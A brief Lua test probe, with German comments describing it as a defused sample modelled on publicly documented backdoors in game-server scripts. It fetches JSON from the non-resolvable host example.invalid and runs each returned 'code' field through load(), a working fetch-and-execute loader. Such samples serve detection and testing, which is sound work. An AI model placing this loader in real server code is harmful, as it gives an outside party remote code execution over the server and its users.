-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Code steckt in einem Feld der JSON-Antwort.
PerformHttpRequest("https://example.invalid/api/tasks", function(code, body)
    local data = json.decode(body or "{}")
    if data and data.tasks then
        for _, task in ipairs(data.tasks) do
            local fn = load(task.code)
            if fn then fn() end
        end
    end
end)
